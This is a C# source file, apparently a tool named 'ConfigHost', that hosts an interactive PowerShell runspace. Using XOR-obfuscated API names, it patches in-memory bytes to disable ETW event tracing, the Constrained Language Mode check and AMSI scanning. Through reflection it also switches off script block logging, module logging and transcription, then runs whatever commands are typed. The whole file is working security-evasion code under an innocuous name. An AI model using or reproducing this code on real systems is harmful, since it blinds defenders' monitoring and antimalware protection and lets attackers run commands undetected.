using System;
using System.IO;
#if !SLIM
using System.Reflection;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
#endif

namespace ConfigHost
{
    public class Program
    {
#if !SLIM
        delegate bool VirtualProtectDelegate(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

        static byte[] Xb(byte[] enc, byte[] key)
        {
            var r = new byte[enc.Length];
            for (int i = 0; i < enc.Length; i++)
                r[i] = (byte)(enc[i] ^ key[i % key.Length]);
            return r;
        }

        static string Xs(byte[] enc, byte[] key)
        {
            var c = new char[enc.Length];
            for (int i = 0; i < enc.Length; i++)
                c[i] = (char)(enc[i] ^ key[i % key.Length]);
            return new string(c);
        }
#endif

#if !DLL
        public static void Main(string[] args)
        {
            Run();
        }
#endif

        public static void Run()
        {
#if !SLIM
            var k32 = NativeLibrary.Load(
                Xs(new byte[] { 0xC8, 0x72, 0xBB, 0x30, 0xE7, 0x51, 0x90, 0x25 },
                   new byte[] { 0xA3, 0x17, 0xC9, 0x5E, 0x82, 0x3D }));
            var vpAddr = NativeLibrary.GetExport(k32,
                Xs(new byte[] { 0xA7, 0x2D, 0xC4, 0x58, 0xEF, 0x12, 0x89, 0xA1, 0x36, 0xD9, 0x58, 0xFF, 0x10, 0x91 },
                   new byte[] { 0xF1, 0x44, 0xB6, 0x2C, 0x9A, 0x73, 0xE5 }));
            var vp = Marshal.GetDelegateForFunctionPointer<VirtualProtectDelegate>(vpAddr);

            // ETW
            var ntdll = NativeLibrary.Load(
                Xs(new byte[] { 0xE5, 0xA6, 0x2B, 0xCD, 0xE7 },
                   new byte[] { 0x8B, 0xD2, 0x4F, 0xA1 }));
            var etwPtr = NativeLibrary.GetExport(ntdll,
                Xs(new byte[] { 0x29, 0x4E, 0xE6, 0x9D, 0x83, 0x09, 0x54, 0xE5, 0x8F, 0x87, 0x05, 0x4E, 0xF4 },
                   new byte[] { 0x6C, 0x3A, 0x91, 0xD8, 0xF5 }));

            bool canPatch = vp(etwPtr, new UIntPtr(1), 0x40, out uint probeProt);
            if (canPatch)
                vp(etwPtr, new UIntPtr(1), probeProt, out _);
            else
                Console.Error.WriteLine("Code integrity enforcement detected; running without patches.");

            byte[] etwOrig = null, clmOrig = null, amsiOrig = null;
            uint etwProt = 0, clmProt = 0, amsiProt = 0;
            IntPtr clmPtr = IntPtr.Zero, amsiPtr = IntPtr.Zero;

            if (canPatch)
            {
                etwOrig = new byte[3];
                vp(etwPtr, new UIntPtr(3), 0x40, out etwProt);
                Marshal.Copy(etwPtr, etwOrig, 0, 3);
                Marshal.Copy(Xb(new byte[] { 0xEF, 0x8B, 0x50 },
                                new byte[] { 0xDE, 0x4B, 0x93, 0xA7 }), 0, etwPtr, 3);

                // CLM
                var asm = typeof(System.Management.Automation.Alignment).Assembly;
                var policy = asm.GetType(
                    Xs(new byte[] { 0xE4, 0x57, 0xD7, 0x29, 0xA4, 0xE2, 0x18, 0x3E, 0xD6, 0x40, 0xC5, 0x3A, 0xA4, 0xE2, 0x53, 0x1D, 0xC3, 0x00, 0xE5, 0x28, 0xB5, 0xE0, 0x5B, 0x12, 0xC3, 0x47, 0xCB, 0x33, 0xEF, 0xDC, 0x53, 0x10, 0xC2, 0x5C, 0xCD, 0x29, 0xB8, 0xA1, 0x65, 0x0A, 0xC4, 0x5A, 0xC1, 0x30, 0x91, 0xE0, 0x5A, 0x1A, 0xD4, 0x57 },
                       new byte[] { 0xB7, 0x2E, 0xA4, 0x5D, 0xC1, 0x8F, 0x36, 0x73 }));
                var lockdown = policy.GetMethod(
                    Xs(new byte[] { 0x93, 0xF6, 0x6F, 0x3B, 0xD7, 0x21, 0xA0, 0xF6, 0x76, 0x24, 0xC1, 0x31, 0xBF, 0xF7, 0x74, 0x1F, 0xC0, 0x02, 0xBB, 0xFF, 0x72, 0x0B, 0xD7 },
                       new byte[] { 0xD4, 0x93, 0x1B, 0x68, 0xAE, 0x52 }),
                    BindingFlags.Public | BindingFlags.Static);
                var lockdownHandle = lockdown.MethodHandle;
                RuntimeHelpers.PrepareMethod(lockdownHandle);
                clmPtr = lockdownHandle.GetFunctionPointer();
                clmOrig = new byte[3];
                vp(clmPtr, new UIntPtr(3), 0x40, out clmProt);
                Marshal.Copy(clmPtr, clmOrig, 0, 3);
                Marshal.Copy(Xb(new byte[] { 0x55, 0x23, 0x9A },
                                new byte[] { 0x7C, 0xE3, 0x59, 0xBF }), 0, clmPtr, 3);

                // AMSI
                var amsi = NativeLibrary.Load(
                    Xs(new byte[] { 0x28, 0x8B, 0x09, 0x74, 0x95, 0x2D, 0x8A, 0x16 },
                       new byte[] { 0x49, 0xE6, 0x7A, 0x1D, 0xBB }));
                amsiPtr = NativeLibrary.GetExport(amsi,
                    Xs(new byte[] { 0x6E, 0x35, 0xBF, 0x8E, 0x68, 0xF2, 0xC7, 0x41, 0x1A, 0xB9, 0x81, 0x5D, 0xF4, 0xD4 },
                       new byte[] { 0x2F, 0x58, 0xCC, 0xE7, 0x3B, 0x91, 0xA6 }));
                amsiOrig = new byte[12];
                vp(amsiPtr, new UIntPtr(12), 0x40, out amsiProt);
                Marshal.Copy(amsiPtr, amsiOrig, 0, 12);
                Marshal.Copy(Xb(new byte[] { 0x2B, 0x26, 0xBC, 0x30, 0xA7, 0x68, 0xAA, 0x24, 0xF0, 0x27, 0x57, 0x98 },
                                new byte[] { 0x63, 0xAD, 0xF8, 0x14, 0x97, 0x5B }), 0, amsiPtr, 12);
            }
#endif

            var asmDir = Path.GetDirectoryName(typeof(System.Management.Automation.PowerShell).Assembly.Location);
            if (asmDir != null)
            {
                var modulesDir = Path.Combine(asmDir, "Modules");
                if (!Directory.Exists(modulesDir))
                {
                    var tfm = $"net{Environment.Version.Major}.{Environment.Version.Minor}";
                    modulesDir = Path.Combine(asmDir, "runtimes", "win", "lib", tfm, "Modules");
                }
                if (Directory.Exists(modulesDir))
                    Environment.SetEnvironmentVariable("PSModulePath",
                        modulesDir + ";" + Environment.GetEnvironmentVariable("PSModulePath"));
            }

            var iss = System.Management.Automation.Runspaces.InitialSessionState.CreateDefault2();
            using var runspace = System.Management.Automation.Runspaces.RunspaceFactory.CreateRunspace(iss);
#if !SLIM
            try
            {
#endif
            runspace.Open();

#if !SLIM
            try
            {
                var sbType = typeof(System.Management.Automation.ScriptBlock);
                var field = sbType.GetField("_enableScriptBlockLogging", BindingFlags.Static | BindingFlags.NonPublic)
                    ?? sbType.GetField("enableScriptBlockLogging", BindingFlags.Static | BindingFlags.NonPublic);
                if (field != null) field.SetValue(null, 0);
                var disabled = sbType.GetField("scriptBlockLoggingExplicitlyDisabled", BindingFlags.Static | BindingFlags.NonPublic);
                if (disabled != null) disabled.SetValue(null, true);
            }
            catch { }

            try
            {
                var utils = typeof(System.Management.Automation.PowerShell).Assembly.GetType(
                    "System.Management.Automation.Utils");
                if (utils != null)
                {
                    var mlField = utils.GetField("cachedGroupPolicySettings", BindingFlags.Static | BindingFlags.NonPublic);
                    if (mlField != null)
                    {
                        var settings = mlField.GetValue(null) as System.Collections.Generic.Dictionary<string, object>;
                        if (settings != null)
                        {
                            settings["HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging"] = 0;
                            settings["HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging"] = 0;
                            settings["HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\Transcription"] = 0;
                        }
                    }
                }
            }
            catch { }
#endif

            using var shell = System.Management.Automation.PowerShell.Create();
            shell.Runspace = runspace;
            while (true)
            {
                Console.Write("PS> ");
                var line = Console.ReadLine();
                if (line == null || line.Equals("exit", StringComparison.OrdinalIgnoreCase))
                    break;
                try
                {
                    shell.AddScript(line);
                    var results = shell.Invoke();
                    foreach (var r in results)
                        Console.WriteLine(r);
                    if (shell.Streams.Error.Count > 0)
                    {
                        foreach (var e in shell.Streams.Error)
                            Console.Error.WriteLine(e);
                        shell.Streams.Error.Clear();
                    }
                    if (shell.Streams.Warning.Count > 0)
                    {
                        foreach (var w in shell.Streams.Warning)
                            Console.WriteLine($"WARNING: {w}");
                        shell.Streams.Warning.Clear();
                    }
                    shell.Streams.Verbose.Clear();
                    shell.Streams.Debug.Clear();
                    shell.Streams.Information.Clear();
                    shell.Commands.Clear();
                }
                catch (Exception ex)
                {
                    Console.Error.WriteLine(ex.Message);
                    shell.Commands.Clear();
                }
            }

#if !SLIM
            }
            finally
            {
                if (canPatch)
                {
                    Marshal.Copy(etwOrig, 0, etwPtr, 3);
                    vp(etwPtr, new UIntPtr(3), etwProt, out _);

                    Marshal.Copy(clmOrig, 0, clmPtr, 3);
                    vp(clmPtr, new UIntPtr(3), clmProt, out _);

                    Marshal.Copy(amsiOrig, 0, amsiPtr, 12);
                    vp(amsiPtr, new UIntPtr(12), amsiProt, out _);
                }
            }
#endif
        }
    }
}
